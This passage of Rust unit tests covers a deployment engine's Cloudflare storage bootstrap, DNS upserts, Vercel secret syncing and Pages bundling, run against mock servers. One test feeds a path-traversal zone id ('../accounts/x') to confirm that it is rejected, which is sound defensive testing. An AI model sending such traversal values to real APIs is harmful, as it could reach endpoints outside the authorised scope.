            project: "w".to_string(),
            project_dir: proj.to_string_lossy().to_string(),
            build_command: "npm run build".to_string(),
            output_dir: ".".to_string(),
            branch: None,
            worker_package_deploy: true,
            compatibility_date: None,
            compatibility_flags: Vec::new(),
            config_path: None,
            config_digest: None,
            created_at: "2026-01-01T00:00:00.000Z".to_string(),
        };
        engine
            .bootstrap_target_storage(&target, Some(&agent_ctx()))
            .await
            .unwrap();
        let cfg = std::fs::read_to_string(proj.join("wrangler.jsonc")).unwrap();
        assert!(cfg.contains("\"database_id\": \"uuid-have\""), "{cfg}");
        assert!(cfg.contains("\"database_id\": \"uuid-new\""), "{cfg}");
        assert!(!cfg.contains("stale-id"), "{cfg}");
        let reqs = reqs.lock().unwrap();
        let posts: Vec<&CapturedRequest> = reqs.iter().filter(|r| r.method == "POST").collect();
        // 1 D1 create + 2 R2 creates (need-bucket, need-preview).
        assert_eq!(posts.len(), 3, "{reqs:?}");
        assert!(posts
            .iter()
            .any(|r| r.path.contains("/d1/database") && r.body.contains("need-db")));
        assert!(posts
            .iter()
            .any(|r| r.path.contains("/r2/buckets") && r.body.contains("need-bucket")));
        assert!(posts
            .iter()
            .any(|r| r.path.contains("/r2/buckets") && r.body.contains("need-preview")));
        assert!(!posts.iter().any(|r| r.body.contains("remote-bucket")));
        assert!(!posts.iter().any(|r| r.body.contains("have-bucket")));
        let _ = std::fs::remove_dir_all(&proj);
    }

    #[tokio::test]
    async fn dns_list_issues_read_only_get_with_pagination() {
        let (mut engine, _dir) = cf_setup();
        dns_upsert_setup(&mut engine);
        let (base, reqs) = spawn_cf_server(r#"{"success":true,"result":[]}"#).await;
        engine.cf_base = base;

        let r = engine
            .dns_list("cf", "zone-123", Some(&agent_ctx()))
            .await
            .unwrap();
        assert_eq!(r.status, 200);
        let req = &reqs.lock().unwrap()[0];
        assert_eq!(req.method, "GET");
        assert!(
            req.path
                .ends_with("/zones/zone-123/dns_records?per_page=100"),
            "{}",
            req.path
        );
    }

    #[tokio::test]
    async fn dns_upsert_creates_when_absent_and_updates_when_present() {
        let (mut engine, _dir) = cf_setup();
        dns_upsert_setup(&mut engine);

        // No matching record -> POST create.
        let (base, reqs) = spawn_cf_server(r#"{"success":true,"result":[]}"#).await;
        engine.cf_base = base;
        engine
            .dns_upsert(
                "cf",
                "zone-123",
                "A",
                "app.example.com",
                "1.2.3.4",
                Some(true),
                Some(120),
                Some(&agent_ctx()),
            )
            .await
            .unwrap();
        {
            // Scope the guard lexically so it is unambiguously released before
            // the awaits below (clippy::await_holding_lock).
            let reqs = reqs.lock().unwrap();
            assert_eq!(reqs[0].method, "GET");
            assert!(reqs[0].path.contains("type=A"), "{}", reqs[0].path);
            assert!(reqs[0].path.contains("name=app.example.com"));
            assert_eq!(reqs[1].method, "POST");
            assert!(reqs[1].body.contains("\"proxied\":true"));
            assert!(reqs[1].body.contains("\"ttl\":120"));
        }

        // Matching record -> PUT update with its id.
        let (base2, reqs2) = spawn_cf_server(
            r#"{"success":true,"result":[{"id":"rec-456","type":"A","name":"app.example.com","content":"1.2.3.4"}]}"#,
        )
        .await;
        engine.cf_base = base2;
        engine
            .dns_upsert(
                "cf",
                "zone-123",
                "A",
                "app.example.com",
                "5.6.7.8",
                None,
                None,
                Some(&agent_ctx()),
            )
            .await
            .unwrap();
        let reqs2 = reqs2.lock().unwrap();
        assert_eq!(reqs2[1].method, "PUT");
        assert!(
            reqs2[1].path.ends_with("/dns_records/rec-456"),
            "{}",
            reqs2[1].path
        );
        assert!(reqs2[1].body.contains("5.6.7.8"));
    }

    #[tokio::test]
    async fn dns_upsert_rejects_path_injection_and_bad_types() {
        let (mut engine, _dir) = cf_setup();
        dns_upsert_setup(&mut engine);
        let err = engine
            .dns_upsert(
                "cf",
                "../accounts/x",
                "A",
                "app.example.com",
                "1.2.3.4",
                None,
                None,
                Some(&agent_ctx()),
            )
            .await
            .unwrap_err();
        assert!(err.to_string().contains("zone id"), "{err}");

        let err = engine
            .dns_upsert(
                "cf",
                "zone-123",
                "NOT-A-TYPE",
                "app.example.com",
                "1.2.3.4",
                None,
                None,
                Some(&agent_ctx()),
            )
            .await
            .unwrap_err();
        assert!(err.to_string().contains("record type"), "{err}");
    }

    #[tokio::test]
    async fn vercel_env_sync_posts_encrypted_value_without_leaking_it() {
        let (mut engine, _dir) = setup();
        grant_vercel_ops(&mut engine);
        engine
            .add_secret(
                "vercel",
                "VERCEL_TOKEN",
                "vercel-token-123456",
                Some(&agent_ctx()),
            )
            .unwrap();
        engine
            .add_secret(
                "vercel",
                "DATABASE_URL",
                "postgres://user:pw@host/db",
                Some(&agent_ctx()),
            )
            .unwrap();
        let (base, reqs) = spawn_cf_server(r#"{"created":{"id":"env_123"}}"#).await;
        engine.vercel_base = base;

        let msg = engine
            .sync_vercel_env(
                "vercel",
                "DATABASE_URL",
                "my-app",
                None,
                "production",
                None,
                Some(&agent_ctx()),
            )
            .await
            .unwrap();
        assert!(!msg.contains("postgres://"), "{msg}");
        assert!(msg.contains("DATABASE_URL"));
        let reqs = reqs.lock().unwrap();
        let req = &reqs[0];
        assert_eq!(req.method, "POST");
        assert!(
            req.path.starts_with("/v10/projects/my-app/env?upsert=true"),
            "{}",
            req.path
        );
        assert_eq!(
            req.header("authorization"),
            Some("Bearer vercel-token-123456")
        );
        assert!(req.body.contains("\"key\":\"DATABASE_URL\""));
        assert!(req.body.contains("\"target\":[\"production\"]"));
        assert!(req.body.contains("postgres://user:pw@host/db"));
    }

    #[tokio::test]
    async fn vercel_env_sync_rejects_unknown_target_and_missing_token() {
        let (mut engine, _dir) = setup();
        grant_vercel_ops(&mut engine);
        engine
            .add_secret("vercel", "APP_KEY", "value", Some(&agent_ctx()))
            .unwrap();
        let err = engine
            .sync_vercel_env(
                "vercel",
                "APP_KEY",
                "my-app",
                None,
                "staging",
                None,
                Some(&agent_ctx()),
            )
            .await
            .unwrap_err();
        assert!(err.to_string().contains("target"), "{err}");

        let err = engine
            .sync_vercel_env(
                "vercel",
                "APP_KEY",
                "my-app",
                None,
                "production",
                None,
                Some(&agent_ctx()),
            )
            .await
            .unwrap_err();
        assert!(err.to_string().contains("VERCEL_TOKEN"), "{err}");
    }
}

#[cfg(test)]
mod pages_deploy_tests {
    use super::*;
    use std::fs;

    #[test]
    fn pages_asset_ignore_list_matches_wrangler() {
        for path in [
            "_worker.js",
            "_worker.js/index.js",
            "_worker.js/chunks/a.mjs",
            "_headers",
            "_redirects",
            "_routes.json",
            "functions/api/[[path]].ts",
            "node_modules/pkg/index.js",
            ".git/config",
            ".env",
            ".env.production",
            ".dev.vars",
            ".npmrc",
        ] {
            assert!(pages_asset_ignored(path), "{path} should be ignored");
        }
        for path in ["index.html", "assets/app.js", "manifest.json"] {
            assert!(!pages_asset_ignored(path), "{path} must stay an asset");
        }
    }

    #[test]
    fn collect_deploy_paths_excludes_worker_and_config() {
        let dir = tempfile::tempdir().unwrap();
        for path in [
            "index.html",
            "_worker.js/index.js",
            "_headers",
            "_routes.json",
            "assets/app.js",
        ] {
            let full = dir.path().join(path);
            fs::create_dir_all(full.parent().unwrap()).unwrap();
            fs::write(&full, b"x").unwrap();
        }
        let mut paths = Vec::new();
        collect_deploy_paths(dir.path(), dir.path(), &mut paths).unwrap();
        let names: Vec<&str> = paths.iter().map(|(rel, _)| rel.as_str()).collect();
        assert_eq!(names, vec!["assets/app.js", "index.html"]);
    }

    #[test]
    fn collect_pages_worker_reads_single_file_bundle() {
        let dir = tempfile::tempdir().unwrap();
        fs::write(dir.path().join("worker.bundle.js"), b"export default {}").unwrap();
        assert_eq!(
            collect_pages_worker(dir.path()).unwrap(),
            Some(b"export default {}".to_vec())
        );
    }

    #[test]
    fn collect_pages_worker_rejects_unbundled_directory() {
        let dir = tempfile::tempdir().unwrap();
        fs::create_dir_all(dir.path().join("_worker.js")).unwrap();
        fs::write(dir.path().join("_worker.js/index.js"), b"export default {}").unwrap();
        let err = collect_pages_worker(dir.path()).unwrap_err();
        assert!(err.to_string().contains("worker.bundle.js"), "{err}");
    }

    #[test]
    fn worker_bundle_has_metadata_and_js_parts() {
        let (boundary, bytes) = build_pages_worker_bundle(
            b"export default {}",
            Some("2025-07-15"),
            &["nodejs_compat".into()],
        )
        .unwrap();
        let text = String::from_utf8_lossy(&bytes);
        assert!(text.contains(&format!("--{}", boundary)));
        assert!(text.contains("name=\"metadata\""));
        assert!(text.contains("\"main_module\":\"index.js\""));
        assert!(text.contains("\"compatibility_date\":\"2025-07-15\""));
        assert!(text.contains("nodejs_compat"));
        assert!(text.contains("name=\"index.js\""));
        assert!(text.contains("export default {}"));
    }
}
